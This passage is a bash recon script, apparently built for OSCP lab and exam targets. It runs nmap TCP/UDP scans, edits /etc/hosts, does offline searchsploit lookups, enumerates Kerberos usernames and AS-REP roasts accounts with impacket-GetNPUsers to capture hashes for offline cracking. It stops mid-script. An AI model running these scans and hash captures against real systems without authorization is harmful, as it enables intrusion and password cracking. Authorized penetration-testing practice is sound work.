#!/bin/bash
# =============================================================================
# OSCP Standalone Box — Initial Enumeration Script (unified)
# Usage: ./enum.sh <IP> [DOMAIN]
#
# Combines the original enum.sh (deep web tooling) with enum-enhanced.sh
# (broader service coverage + web-vuln candidate detection). Originals kept
# in ./old/. Runs FROM your attacker box AGAINST a remote target — this is
# pre-foothold external recon, not privilege escalation.
#
# Phases:
#   1. Quick TCP scan  (foreground — results needed first)
#   2. Full TCP + UDP  (background immediately)
#   3. Service enum    (nmap scripts, banner grabs, null sessions — foreground/fast)
#   4. Slow tools      (gobuster, feroxbuster, nikto, enum4linux — background)
#   5. Wait full TCP   → targeted scan on new ports
#   6. Wait UDP        → check UDP SNMP/DNS
#   7. Wait slow tools → print summary
#
# Service coverage: FTP, Telnet, SSH, Finger, SMTP, DNS, Kerberos, POP3, IMAP,
#   HTTP/S (deep web enum + vuln-candidate detection), SMB, SNMP, LDAP, NFS/RPC,
#   MySQL, MSSQL, Oracle, PostgreSQL, RDP, VNC, WinRM, Redis, rsync, Memcached,
#   Elasticsearch, CouchDB, Consul, Java-Debug, Solr, Kibana, Cassandra, Kafka.
#
# NOTE: the web vuln-candidate detectors (SQLi/SSTI/XXE/SSRF/upload/etc.) are
# intentionally noisy heuristics — treat their hits as leads to verify by hand.
# =============================================================================

# ── Require root ─────────────────────────────────────────────────────────────
# UDP/SNMP need raw-socket access, so the script used to escalate per-call via an
# internal `sudo nmap ...` instead of running the whole thing as root. That meant
# those specific calls depended on sudo's cached-credential TIMESTAMP staying
# valid for the rest of the run — if it expired mid-run (default ~15min, easily
# outlived by a full enumeration), the backgrounded `sudo nmap -sU ...` silently
# blocked waiting on a password prompt that was being swallowed by `&>/dev/null`
# and would never arrive. No error, no output — it just hung forever, which is
# exactly "the UDP scan never completes." Requiring root for the whole run removes
# sudo's cache from the picture entirely: once this process itself is root, there
# is no timestamp left to expire. Output file ownership is restored to the
# invoking user at the end (see prune_empty) so the recon tree isn't left
# root-owned.
if [[ "$EUID" -ne 0 ]]; then
    echo "ERROR: this script must be run as root (needed for UDP/SNMP raw-socket scans)."
    echo "       Re-run with: sudo $0 $*"
    exit 1
fi

set -o pipefail
# Enable job control (monitor mode) so every `cmd &` background job gets its OWN
# process group, separate from this script's. WITHOUT this, a backgrounded tool
# shares the script's process group, and a terminal Ctrl+C (which the kernel
# delivers to the WHOLE foreground process group) hits every running background
# job directly and kills them all at once — not just the one step you're trying
# to skip. WITH it, the terminal's SIGINT only ever reaches this script (which
# traps it below), making _skip_current_step/_kill_tree the sole way a background
# job gets killed, so a single Ctrl+C precisely skips one step as documented.
# Traded off deliberately: real job control also hands the tty's foreground
# status to whatever FOREGROUND (non-backgrounded) command is currently running,
# so Ctrl+C during one of those (most nmap/curl calls between background phases)
# may kill that tool directly without this script's own trap firing — losing the
# "[*] Ctrl+C — skipping..." message and the double-tap-abort window for that one
# moment. The script still moves on to the next line either way (nothing here
# relies on set -e), so this is a cosmetic/safety-net loss during foreground
# steps only, accepted in exchange for fixing the background-wait case above.
set -m

# ── Colours ──────────────────────────────────────────────────────────────────
RED='\033[0;31m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
BLUE='\033[0;34m'; CYAN='\033[0;36m'; MAGENTA='\033[1;35m'; BOLD='\033[1m'; NC='\033[0m'

log()     { echo -e "${GREEN}[+]${NC} $*"; }
info()    { echo -e "${CYAN}[*]${NC} $*"; }
warn()    { echo -e "${YELLOW}[!]${NC} $*"; }
section() { echo -e "\n${BOLD}${BLUE}══════════════════════════════════════${NC}"; \
            echo -e "${BOLD}${BLUE}  [$(date +%H:%M:%S)] $*${NC}"; \
            echo -e "${BOLD}${BLUE}══════════════════════════════════════${NC}"; }
# cmd() mirrors the exact command to stdout so it is captured, in order, in the
# whole-run transcript (enum.log) for re-running / report screenshots. It goes to
# stdout (not /dev/tty) so it flows through the tee logger; colours show on screen
# and are stripped from the file (see the exec line below).
cmd()     { echo -e "${MAGENTA}  [CMD] \$ $*${NC}"; }
# fetch() runs curl to a file with the full URL recorded as a header in the file
# (so an opened output file says which URL produced it) AND mirrored into the
# transcript via cmd(). Usage: fetch <outfile> <url> [extra curl args...]
# $K_FLAG (set per HTTP/HTTPS port in enum_http) is inherited by dynamic scope.
fetch() {
    local out="$1" url="$2"; shift 2
    cmd "curl $K_FLAG $* '$url'"
    { printf '# URL: %s\n# ---\n' "$url"
      curl $K_FLAG "$@" "$url" 2>/dev/null; } | tee "$out"
}

# ── Ctrl+C handling ──────────────────────────────────────────────────────────
# One Ctrl+C kills the current step and the script continues to the next step; a
# second Ctrl+C within 2s aborts the whole run. The handler returns WITHOUT exiting
# on a single tap, so bash resumes after the (now-killed) step. The transcript logger
# ignores INT (see the exec line), so skipping a step never kills logging.
#
# Timing is in NANOSECONDS (date +%s%N) with a 0.3s debounce, NOT whole seconds. This
# matters under `sudo ./enum.sh`: a single Ctrl+C then delivers SIGINT twice almost at
# once (the tty signals the process group AND sudo forwards it). With the old 1-second
# granularity both landed in the same second and the duplicate tripped the "second
# Ctrl+C" abort, so a single tap silently killed the whole run. Coalescing sub-0.3s
# repeats treats one physical press as one skip.
#
# Skipping is ACTIVE: _skip_current_step kills the step's process(es) rather than
# relying on SIGINT reaching them — robust for a backgrounded scan we're `wait`ing on
# (set CUR_WAIT_PID around the wait) and for a foreground tool that swallows SIGINT.
_LAST_INT=0            # nanoseconds of the last honoured Ctrl+C
CUR_WAIT_PID=""        # PID currently being wait'ed on; skipped precisely when set

# Recursively SIGTERM a process and all descendants (children first) so a pipeline
# (prog | tee) is taken down whole, no orphans.
_kill_tree() {
    local p="$1" c
    for c in $(pgrep -P "$p" 2>/dev/null); do _kill_tree "$c"; done
    kill -TERM "$p" 2>/dev/null
}

# End the current step. If we're blocked on a specific background scan (CUR_WAIT_PID),
# kill just that so `wait` returns. Otherwise kill every direct child of the script
# (the current foreground tool) EXCEPT the tee/sed transcript logger.
_skip_current_step() {
    if [[ -n "$CUR_WAIT_PID" ]]; then
        _kill_tree "$CUR_WAIT_PID"
        return
    fi
    local kid cmdname
    for kid in $(pgrep -P $$ 2>/dev/null); do
        cmdname=$(cat "/proc/$kid/comm" 2>/dev/null)
        [[ "$cmdname" == tee || "$cmdname" == sed ]] && continue   # never kill the logger
        _kill_tree "$kid"
    done
}

_on_int() {
    local now; now=$(date +%s%N)
    local delta=$(( now - _LAST_INT ))
    # Coalesce the duplicate SIGINT a single Ctrl+C generates under sudo (arrives within
    # a few ms): ignore anything < 0.3s after the last honoured one.
    (( _LAST_INT > 0 && delta < 300000000 )) && return
    # A deliberate second tap (0.3s–2s after the first) aborts the whole run.
    if (( _LAST_INT > 0 && delta < 2000000000 )); then
        echo -e "\n${RED}${BOLD}[!] Second Ctrl+C — aborting run.${NC}"
        _skip_current_step
        exit 130
    fi
    _LAST_INT=$now
    echo -e "\n${YELLOW}${BOLD}[!] Ctrl+C — skipping current step. Press Ctrl+C again within 2s to quit.${NC}"
    _skip_current_step
}

# ── Prune empty output artifacts (runs on normal exit AND on abort) ───────────
# Remove 0-byte files and the now-empty directories they leave behind, so the tree
# holds only real data. Guards:
#   * only runs once, and only when IPDIR is a real directory (never an empty path
#     on an early exit — an unguarded `find "" -delete` would hit the CWD);
#   * keeps FINDINGS.txt (a top-level deliverable the summary + docs reference);
#   * enum.log is never empty (live transcript), so it is never matched.
# NOTE: empty gobuster-full / ferox / nikto results are also should_skip cache markers,
# so pruning them means a cache-less resume re-runs those scans (accepted trade-off).
_PRUNED=false
prune_empty() {
    $_PRUNED && return; _PRUNED=true
    [[ -n "${IPDIR:-}" && -d "$IPDIR" ]] || return
    section "Cleanup — pruning empty files & folders"
    cmd "find $IPDIR -type f -empty ! -name FINDINGS.txt -delete ; find $IPDIR -depth -type d -empty -delete"
    local n; n=$(find "$IPDIR" -type f -empty ! -name FINDINGS.txt 2>/dev/null | wc -l)
    find "$IPDIR" -type f -empty ! -name FINDINGS.txt -delete 2>/dev/null || true
    find "$IPDIR" -depth -type d -empty -delete 2>/dev/null || true
    log "Pruned ${n} empty file(s) and any empty directories."

    # The whole run is now required to run as root (see the top of the script),
    # so every file under $IPDIR was written root-owned. Hand the recon tree back
    # to whoever actually invoked sudo, so it's browsable/editable/deletable
    # without needing sudo afterward. $SUDO_USER is unset only if someone is
    # logged in as root directly (nothing to hand back to in that case).
    if [[ -n "${SUDO_USER:-}" ]]; then
        local sudo_group; sudo_group=$(id -gn "$SUDO_USER" 2>/dev/null || echo "$SUDO_USER")
        chown -R "${SUDO_USER}:${sudo_group}" "$IPDIR" 2>/dev/null || true
        log "Output ownership restored to ${SUDO_USER} → $IPDIR"
    fi
}

# ── Arguments ────────────────────────────────────────────────────────────────
usage() {
    echo ""
    echo "  Usage: sudo $0 [-f|--force] [--tunnel] [-o DIR] [-d DOMAIN] <IP> [DOMAIN]"
    echo ""
    echo "    Must be run as root (sudo) — required for the UDP/SNMP raw-socket scans."
    echo "    IP        Target IP address"
    echo "    DOMAIN    Optional hostname (e.g. target.htb) — added to /etc/hosts."
    echo "              Give it positionally after the IP, or with -d/--domain."
    echo "              If omitted, an AD realm is auto-detected from the quick scan"
    echo "              (LDAP/RDP domain fields) so kerbrute/AS-REP can still run."
    echo "    -f        Force: re-run slow scans even if cached output exists"
    echo "              (--force). Default is to skip scans whose output is already"
    echo "              present (resume a crashed run / re-run with a new DOMAIN)."
    echo "              NOTE: cached results may be stale if the target changed."
    echo "    --tunnel  Target is reached over a pivot (e.g. ligolo route). Makes"
    echo "              nmap tunnel-safe: forces -Pn and -sT, drops the full-scan"
    echo "              --min-rate, and SKIPS the UDP scan (slow/unreliable over a"
    echo "              tunnel). Other tools (nxc/impacket/etc.) already route natively."
    echo "    -o DIR    Output BASE directory (--output). The target's loot goes in"
    echo "              DIR/<IP>/. Default: ./recon  →  e.g. -o ~/Desktop/OSCP1 puts"
    echo "              everything under ~/Desktop/OSCP1/<IP>/."
    echo ""
    echo "  Example: sudo $0 10.10.10.100 target.htb"
    echo "  Example: sudo $0 192.168.118.172 -d vault.offsec"
    echo "  Example: sudo $0 --tunnel 172.16.118.202 oscp.exam"
    echo "  Example: sudo $0 -o ~/Desktop/OSCP1 192.168.1.1"
    echo ""
    exit 1
}

FORCE=false
TUNNEL=false
OUTDIR_BASE="./recon"
IP=""
DOMAIN=""
while [[ $# -gt 0 ]]; do
    case "$1" in
        -h|--help)    usage ;;
        -f|--force)   FORCE=true ;;
        --tunnel)     TUNNEL=true ;;
        -o|--output)
            shift
            [[ -z "${1:-}" ]] && { echo "ERROR: -o/--output requires a directory"; usage; }
            OUTDIR_BASE="$1" ;;
        -o=*|--output=*)
            OUTDIR_BASE="${1#*=}" ;;
        -d|--domain)
            shift
            [[ -z "${1:-}" ]] && { echo "ERROR: -d/--domain requires a hostname"; usage; }
            DOMAIN="$1" ;;
        -d=*|--domain=*)
            DOMAIN="${1#*=}" ;;
        *)
            if [[ -z "$IP" ]];       then IP="$1"
            elif [[ -z "$DOMAIN" ]]; then DOMAIN="$1"
            fi ;;
    esac
    shift
done

[[ -z "$IP" ]] && usage

# Reject a flag-shaped value that landed in the DOMAIN slot (e.g. running
# "enum.sh <IP> -d vault.offsec" on an older build would have set DOMAIN='-d'
# and silently dropped the real name). Catch it loudly instead of enumerating
# a garbage domain and writing it to /etc/hosts.
if [[ -n "$DOMAIN" && "$DOMAIN" == -* ]]; then
    echo "ERROR: DOMAIN '$DOMAIN' looks like a flag, not a hostname."
    echo "       Use:  $0 <IP> <DOMAIN>   or   $0 -d <DOMAIN> <IP>"
    usage
fi

# Expand a leading ~ in case it was quoted (shell wouldn't have expanded it then).
OUTDIR_BASE="${OUTDIR_BASE/#\~/$HOME}"

# ── nmap transport wrapper (tunnel-aware) ────────────────────────────────────
# Over a pivot (ligolo), ICMP host-discovery is unreliable (nmap may mark the host
# "down" and skip it) and raw SYN can be lossy — so under --tunnel we force -Pn and
# -sT on every nmap call that goes through this wrapper. With --tunnel off these are
# empty and the call is unchanged. `sudo nmap` (UDP/SNMP) bypasses this wrapper on
# purpose; the UDP scan is skipped entirely under --tunnel anyway.
NMAP_SCANTYPE=""; NMAP_HOSTDISC=""
if [[ "$TUNNEL" == true ]]; then
    NMAP_SCANTYPE="-sT"; NMAP_HOSTDISC="-Pn"
fi
nmap() { command nmap $NMAP_SCANTYPE $NMAP_HOSTDISC "$@"; }

# ── Wordlists ────────────────────────────────────────────────────────────────
DIR_MEDIUM="/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt"
RAFT_SMALL="/usr/share/seclists/Discovery/Web-Content/raft-small-words.txt"
VHOST_WL="/usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt"
SNMP_WL="/usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt"
# Username list for Kerberos userenum (item 7). Enumeration only — never used to spray.
# MUST stay a SANE size: kerbrute sends one AS-REQ per name, so a multi-million-line
# list is hours of traffic hammering a single DC — the old xato 10M dump default
# literally ran a target into an actual shutdown. So we default to a curated,
# AD-sized username list (first of these that exists) and NEVER the 10M dump. Override
# via KERB_USERLIST in enum.conf (sourced below, so it wins over this default). The
# kerbrute block also hard-caps the list size (KERB_MAX_USERS) and refuses to run
# against anything larger, as a backstop against a huge list slipping back in.
KERB_USERLIST=""
for _kl in \
    /usr/share/seclists/Usernames/Names/names.txt \
    /usr/share/seclists/Usernames/cirt-default-usernames.txt \
    /usr/share/seclists/Usernames/top-usernames-shortlist.txt; do
    [[ -f "$_kl" ]] && { KERB_USERLIST="$_kl"; break; }
done
unset _kl
# Hard ceiling on kerbrute's username list (line count). names.txt is ~10k; this
# blocks the 8-10M xato dumps outright. Raise it in enum.conf only if you truly
# mean to, and expect a long, loud run against the DC.
KERB_MAX_USERS=100000

# Verify wordlists exist; warn but continue if missing
for WL in "$DIR_MEDIUM" "$RAFT_SMALL" "$VHOST_WL"; do
    [[ -f "$WL" ]] || warn "Wordlist not found: $WL"
done

# ── Local config (secrets) ────────────────────────────────────────────────────
# Optional per-operator settings sourced from enum.conf next to this script. Keeps
# API tokens OUT of the committed script so it is safe to share — enum.conf is
# gitignored; copy enum.conf.example to enum.conf and fill in your own values.
# Resolve relative to the SCRIPT, not $PWD: the run cd's into recon/<IP>/<port>/
# dirs constantly (see pdir), so a CWD-relative path would miss the file. Done
# before any pdir call so the token is in scope everywhere below.
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
WPSCAN_API_TOKEN=""          # wpscan API token (https://wpscan.com/profile) — pulls the vuln DB
WPSCAN_THREADS=""            # wpscan --max-threads (blank → 20; wpscan's own default is 5)
if [[ -f "$SCRIPT_DIR/enum.conf" ]]; then
    # shellcheck source=/dev/null
    source "$SCRIPT_DIR/enum.conf"
fi

# ── Cache guard ───────────────────────────────────────────────────────────────
# should_skip <marker-file>: true when the marker exists non-empty AND --force is off,
# so a completed slow scan is not re-run on a resume. --force (FORCE=true) always reruns.
should_skip() { [[ "$FORCE" == false && -s "$1" ]]; }

# ── Background job tracking ───────────────────────────────────────────────────
declare -a BG_PIDS=()
declare -a BG_DESCS=()

bg_launch() {
    # bg_launch "description" command args...
    local desc="$1"; shift
    "$@" &>/dev/null &
    BG_PIDS+=("$!")
    BG_DESCS+=("$desc")
    info "Launched background: $desc [PID: $!]"
}

# ── Consolidated findings (item 2) ─────────────────────────────────────────────
# finding "msg": highlight like warn AND append to recon/<IP>/FINDINGS.txt so every
# real hit lands in one triage file regardless of which per-service dir it came from.
# Uses absolute $IPDIR because pdir changes the working directory per service.
finding() { warn "$*"; echo -e "[$(date +%H:%M:%S)] $*" >> "$IPDIR/FINDINGS.txt"; }

# ── searchsploit (item 1) ──────────────────────────────────────────────────────
# OFFLINE search of the local exploit-db copy against an nmap XML — identifies
# candidate exploits, never connects to or attacks the target. OSCP-safe.
#
# Parses the XML for each open port's product+version itself (rather than the flat
# `searchsploit --nmap` dump) so it can:
#   • write a per-service header  →  "tcp/22  ssh  OpenSSH 7.6p1"  above that port's hits
#   • run LAYERED queries per service — most-specific version first, then broadening
#     by dropping one dotted component each round down to major.minor
#     (OpenSSH 7.6p1 → 7.6 ;  1.2.35 → 1.2). Catches exploits indexed under a looser
#     version than the exact banner. We stop at major.minor on purpose: a bare major
#     ("7") floods the results with noise.
#   • drop Denial-of-Service entries (title "Denial of Service"/"(DoS)" or /dos/ EDB
#     path) — not useful on OSCP.
# Still strictly offline: every call is `searchsploit <terms>` against the local DB.
run_searchsploit() {
    local xml="$1" out="$2"
    command -v searchsploit &>/dev/null || return 0
    [[ -f "$xml" ]] || return 0

    # searchsploit leaks ANSI (SGR colour + \x1b[K erase) even when redirected — strip it.
    local STRIP='s/\x1b\[[0-9;]*[mK]//g'
    # DoS entries: title "Denial of Service"/"(DoS)", or the /dos/ exploit-db path.
    local DOS='denial of service|\(dos\)|/dos/'
    : > "$out"

    local any=false line proto portid svc svcname product version v0 vn trunc hits q
    local -a queries
    # nmap XML keeps a port's <state>/<service> children on the same line as <port>,
    # so proto/portid/name/product/version all come off one record.
    while IFS= read -r line; do
        [[ "$line" == *"<service "* && "$line" == *"product="* ]] || continue
        proto=$(sed -nE 's/.*<port protocol="([^"]+)".*/\1/p' <<<"$line")
        portid=$(sed -nE 's/.*portid="([0-9]+)".*/\1/p'       <<<"$line")
        svc=$(grep -oE '<service [^>]*>' <<<"$line" | head -1)
        svcname=$(sed -nE 's/.*name="([^"]*)".*/\1/p'    <<<"$svc")
        product=$(sed -nE 's/.*product="([^"]*)".*/\1/p' <<<"$svc")
        version=$(sed -nE 's/.*version="([^"]*)".*/\1/p' <<<"$svc")
        [[ -z "$product" ]] && continue

        # Layered version list, most → least specific.
        v0=$(awk '{print $1}' <<<"$version")             # first token, e.g. 7.6p1
        vn=$(grep -oE '^[0-9]+(\.[0-9]+)*' <<<"$v0")      # numeric core,  e.g. 7.6
        queries=()
        [[ -n "$v0" ]]                 && queries+=("$v0")
        [[ -n "$vn" && "$vn" != "$v0" ]] && queries+=("$vn")
        trunc="$vn"
        while [[ "$trunc" == *.*.* ]]; do                # drop a component; stop at major.minor
            trunc="${trunc%.*}"
            queries+=("$trunc")
        done
        [[ ${#queries[@]} -eq 0 ]] && queries+=("")       # no version → one product-only pass

        # Run each layer; keep de-duplicated non-DoS result rows (path col = exploits/|shellcodes/).
        hits=$(
            for q in "${queries[@]}"; do
                searchsploit $product $q 2>/dev/null | sed -r "$STRIP"
            done \
              | grep -E '\| *(exploits|shellcodes)/' \
              | grep -viE "$DOS" \
              | sort -u
        )
        if [[ -n "$hits" ]]; then
            any=true
            {
                echo "===== ${proto}/${portid}  ${svcname}  ${product} ${version} ====="
                echo "      queried: ${product} {${queries[*]}}  (DoS filtered)"
                echo "$hits"
                echo ""
            } >> "$out"
        fi
    done < "$xml"

    # Fallback: XML had no parseable product/version lines → original --nmap mode,
    # still ANSI-stripped and DoS-filtered, so we never regress to empty output.
    if [[ "$any" == false ]]; then
        searchsploit --nmap "$xml" 2>/dev/null \
            | sed -r "$STRIP" | grep -viE "$DOS" > "$out" || true
    fi
}

# asrep_roast <usersfile> — AS-REP roast the given users with GetNPUsers (-no-pass,
# NO credentials/passwords sent; exam-legal). Call this ONLY with a KNOWN/validated
# user list — anon-harvested names plus kerbrute-confirmed hits — NEVER a raw
# mega-wordlist. GetNPUsers sends one AS-REQ per name and the KDC answers
# KDC_ERR_C_PRINCIPAL_UNKNOWN for every nonexistent user, so feeding it the 10M-line
# xato list means ~10M error lines and pointless AS-REQ noise against the DC. That
# is exactly the flood this function exists to prevent: validate usernames first
# (kerbrute), roast second. Assumes cwd is $IPDIR/88; writes hashcat-format hashes
# for any pre-auth-disabled account to ./ad/asrep-hashes.txt (crack offline, -m 18200).
asrep_roast() {
    local usersfile="$1"
    [[ -z "$DOMAIN" ]] && return 0                       # realm required
    if ! command -v impacket-GetNPUsers &>/dev/null; then
        warn "impacket-GetNPUsers not found — manual: impacket-GetNPUsers ${DOMAIN}/ -dc-ip $IP -usersfile <users> -no-pass -format hashcat"
        return 0
    fi
    if [[ ! -s "$usersfile" ]]; then
        info "AS-REP roast skipped — no validated usernames yet (need anon-enum or kerbrute hits first; never roast the raw wordlist)."
        return 0
    fi
    mkdir -p ./ad
    info "GetNPUsers — AS-REP roast of $(wc -l < "$usersfile") validated user(s) (pre-auth-disabled accounts, no creds)..."
    cmd "impacket-GetNPUsers ${DOMAIN}/ -dc-ip $IP -usersfile $usersfile -no-pass -format hashcat -outputfile ./ad/asrep-hashes.txt"
    impacket-GetNPUsers "${DOMAIN}/" -dc-ip "$IP" -usersfile "$usersfile" \
        -no-pass -format hashcat -outputfile ./ad/asrep-hashes.txt 2>/dev/null | tee ./ad/asrep-output.txt || true
    log "GetNPUsers → ./ad/asrep-hashes.txt (crack offline: hashcat -m 18200)"
    [[ -s ./ad/asrep-hashes.txt ]] && finding "AS-REP roastable hashes captured (port 88) — crack offline (hashcat -m 18200) → ./88/ad/asrep-hashes.txt"
}

# ── Tool preflight (item 3) ─────────────────────────────────────────────────────
# Report which expected tools are missing up front. Non-fatal: every service block
# already guards its calls with `|| true`, so a missing tool just skips that step.
preflight() {
    local missing=()
    for t in nmap nxc gobuster feroxbuster ffuf nikto whatweb enum4linux-ng rpcclient \
             onesixtyone snmpwalk ldapsearch smbclient smbmap redis-cli searchsploit \
             git-dumper cewl wpscan kerbrute mongosh whois impacket-GetNPUsers wget; do
        command -v "$t" &>/dev/null || missing+=("$t")
    done
    if [[ ${#missing[@]} -gt 0 ]]; then
        warn "Missing tools (steps using them will be skipped): ${missing[*]}"
    else
        log "All expected tools present."
    fi
}

# ── Setup ────────────────────────────────────────────────────────────────────
section "Setup — $IP${DOMAIN:+ ($DOMAIN)}"

# Per-target working dir: <OUTDIR_BASE>/<IP>/ (default ./recon/<IP>/, override with -o).
# Every per-service subdir below is created relative to here, so all loot for this
# target is self-contained. Run against many boxes with zero collisions.
mkdir -p "${OUTDIR_BASE}/${IP}" || { echo "ERROR: could not create ${OUTDIR_BASE}/${IP}"; exit 1; }
cd "${OUTDIR_BASE}/${IP}" || { echo "ERROR: could not cd into ${OUTDIR_BASE}/${IP}"; exit 1; }
IPDIR="$PWD"                         # <base>/<IP> root — host-wide scans live here

# Item 8: tee the whole run to recon/<IP>/enum.log. Background jobs already redirect
# their own output to /dev/null, so only foreground status/output reaches the log.
# tee keeps colours on the terminal; the sed branch strips ANSI so the file is
# clean/greppable. `trap '' INT; exec` makes BOTH tee and sed ignore Ctrl+C (an
# ignored signal disposition survives exec), so skipping a step (trap below) never
# kills the logger. `>>` appends, matching the previous `tee -a` behaviour.
exec > >(trap '' INT; exec tee >(trap '' INT; exec sed -u 's/\x1b\[[0-9;]*m//g' >> "$IPDIR/enum.log")) 2>&1
# One Ctrl+C skips the current step; a second within 2s quits (see _on_int above).
trap _on_int INT
# Prune empty outputs on EVERY exit path — normal completion, skip-then-finish, and the
# double-Ctrl+C abort (_on_int ends in `exit 130`, which fires the EXIT trap). Routing
# TERM/HUP through `exit` makes a kill/hangup run the EXIT trap too. IPDIR is set above,
# so the prune guard sees a real directory.
trap prune_empty EXIT
trap 'exit 130' TERM HUP

log "Working directory: $IPDIR"
[[ "$FORCE" == true ]]  && info "Force mode ON — cached scans will be re-run."
[[ "$TUNNEL" == true ]] && info "Tunnel mode ON — nmap uses -sT -Pn, no min-rate, UDP skipped."
# Start a fresh findings file each run (hits are re-derived from scan output below).
: > "$IPDIR/FINDINGS.txt"
preflight

# Enter a per-port output folder: recon/<IP>/<port>/ (with an nmap/ subdir ready).
# Absolute cd, so it is safe no matter the current dir; after this, every relative
# ./tool/ path in a service block lands under that port's folder. Host-wide scans
# (quick/full/udp/targeted) are written before any pdir call, so they stay in ./nmap.
pdir() { mkdir -p "$IPDIR/$1/nmap"; cd "$IPDIR/$1"; }

mkdir -p ./nmap
log "Per-port folders are created on demand; host-wide nmap scans stay in ./nmap/."

# add_host_entry <name> — map $IP → <name> in /etc/hosts, collision-safe.
# Resolve the name to the IP it currently maps to (if any), matching the name as a
# whole field on a non-comment line — NOT a loose substring. This matters on OSCP,
# where several boxes (standalones + the AD set) all report the same name (e.g.
# oscp.exam): /etc/hosts is name→ONE IP, so a name must point at a single box. We
# add only the exact IP+name pair, and refuse to clobber a name that already points
# elsewhere — reserve the shared domain for the AD-set DC and target colliding
# standalones by IP (tools take -dc-ip/--dc directly).
add_host_entry() {
    local name="$1" existing_ip
    [[ -z "$name" ]] && return 0
    existing_ip=$(awk -v d="$name" '$1 !~ /^#/ { for (i=2;i<=NF;i++) if ($i==d) { print $1; exit } }' /etc/hosts 2>/dev/null)
    if [[ -z "$existing_ip" ]]; then
        echo "$IP $name" | sudo tee -a /etc/hosts > /dev/null
        log "Added to /etc/hosts: $IP $name"
    elif [[ "$existing_ip" == "$IP" ]]; then
        info "$name already maps to $IP in /etc/hosts"
    else
        warn "COLLISION: '$name' already maps to $existing_ip, not $IP."
        warn "  Multiple boxes claim this name (OSCP reuses naming across standalones)."
        warn "  Left /etc/hosts untouched. Reserve '$name' for the AD-set DC; for THIS"
        warn "  box use a unique alias or target it by IP (pass tools -dc-ip $IP)."
    fi
}

[[ -n "$DOMAIN" ]] && add_host_entry "$DOMAIN"

# ── Phase 1: Quick TCP Scan ───────────────────────────────────────────────────
section "Phase 1 — Quick TCP Scan (top 1000 ports)"
if should_skip ./nmap/quick.gnmap; then
    log "[cached] Quick scan already present → ./nmap/quick.* (use --force to re-run)"
else
    info "nmap -sC -sV → ./nmap/quick.*"
    cmd "nmap -sC -sV -oA ./nmap/quick $IP"
    nmap -sC -sV -oA ./nmap/quick "$IP"
    log "Quick scan done."
fi

# ── Auto-detect AD realm from the quick scan ─────────────────────────────────
# If no DOMAIN was given on the command line, try to recover the AD DNS domain
# from the quick-scan output so kerbrute / AS-REP / LDAP user-enum / zone-transfer
# can run without a manual re-run. A Windows DC advertises its domain in several
# -sC fields: the LDAP service line "(Domain: <fqdn>, Site: ...)" and RDP's
# rdp-ntlm-info "DNS_Domain_Name:" / "DNS_Tree_Name:". We take FQDN-shaped values
# (must contain a dot — excludes the short NetBIOS name) and pick the most common.
# Detection is best-effort: if nothing is found, DOMAIN stays empty and the AD
# blocks warn+skip exactly as before. An explicit DOMAIN arg always wins.
if [[ -z "$DOMAIN" && -f ./nmap/quick.nmap ]]; then
    DETECTED_DOMAIN=$(grep -aoiE '(Domain|DNS_Domain_Name|DNS_Tree_Name): [A-Za-z0-9._-]+' ./nmap/quick.nmap 2>/dev/null \
        | sed -E 's/^[^:]+:[[:space:]]*//' \
        | grep -F '.' \
        | tr 'A-Z' 'a-z' \
        | sort | uniq -c | sort -rn | awk 'NR==1 {print $2}')
    if [[ -n "$DETECTED_DOMAIN" ]]; then
        DOMAIN="$DETECTED_DOMAIN"
        log "Auto-detected AD realm from quick scan: $DOMAIN"
        info "  Using it for kerbrute / AS-REP / LDAP user-enum / zone transfer."
        add_host_entry "$DOMAIN"
    fi
fi

# searchsploit (item 1) — offline exploit-db lookup on the quick-scan versions.
mkdir -p ./exploits
run_searchsploit ./nmap/quick.xml ./exploits/quick.txt
[[ -s ./exploits/quick.txt ]] && finding "searchsploit (quick) matches → ./exploits/quick.txt"

# ── Phase 2: Background Scans ────────────────────────────────────────────────
section "Phase 2 — Launching Background Scans"

if should_skip ./nmap/full.gnmap; then
    log "[cached] Full TCP scan already present → ./nmap/full.* (use --force to re-run)"
    FULL_TCP_PID=""
else
    # Under --tunnel the nmap wrapper adds -sT -Pn, and we drop --min-rate (too lossy
    # through a pivot). Otherwise keep the fast rate for a direct LAN scan.
    if [[ "$TUNNEL" == true ]]; then
        info "Full TCP scan (all 65535 ports, tunnel-safe) → ./nmap/full.*"
        cmd "nmap -p- --open -oA ./nmap/full $IP  (backgrounded, output → ./nmap/full.*)"
        nmap -p- --open -oA ./nmap/full "$IP" &>/dev/null &
    else
        info "Full TCP scan (all 65535 ports) → ./nmap/full.*"
        cmd "nmap -p- --min-rate 5000 --open -oA ./nmap/full $IP  (backgrounded, output → ./nmap/full.*)"
        nmap -p- --min-rate 5000 --open -oA ./nmap/full "$IP" &>/dev/null &
    fi
    FULL_TCP_PID=$!
    log "Full TCP scan running [PID: $FULL_TCP_PID]"
fi

if [[ "$TUNNEL" == true ]]; then
    info "Tunnel mode — skipping UDP scan (slow/unreliable over a pivot)."
    UDP_PID=""
elif should_skip ./nmap/udp-top100.gnmap; then
    log "[cached] UDP scan already present → ./nmap/udp-top100.* (use --force to re-run)"
    UDP_PID=""
else
    info "UDP top-100 scan → ./nmap/udp-top100.*"
    # UDP scans can legitimately take a long time (retransmit/timeout tuning against
    # a filtered host), and since this targets ONE host, nmap writes nothing to the
    # -oA files until the whole scan finishes — so there's nothing to inspect from
    # the final output mid-run. --stats-every gives a periodic ETA/progress line
    # instead, and routing it to its own log (instead of /dev/null) makes that
    # visible on demand: tail -f ./nmap/udp-top100-progress.log from another
    # terminal while it runs, rather than flying blind until it's done.
    cmd "sudo nmap -sU --top-ports 100 --stats-every 15s -oA ./nmap/udp-top100 $IP  (backgrounded, progress → ./nmap/udp-top100-progress.log, output → ./nmap/udp-top100.*)"
    sudo nmap -sU --top-ports 100 --stats-every 15s -oA ./nmap/udp-top100 "$IP" \
        &> ./nmap/udp-top100-progress.log &
    UDP_PID=$!
    log "UDP scan running [PID: $UDP_PID] — tail -f ./nmap/udp-top100-progress.log to watch progress"
fi

# ── Parse Open Ports ──────────────────────────────────────────────────────────
OPEN_PORTS=$(grep "open" ./nmap/quick.gnmap 2>/dev/null \
    | grep -oP '\d+/open' | cut -d/ -f1 | sort -un | paste -sd, || true)

if [[ -z "$OPEN_PORTS" ]]; then
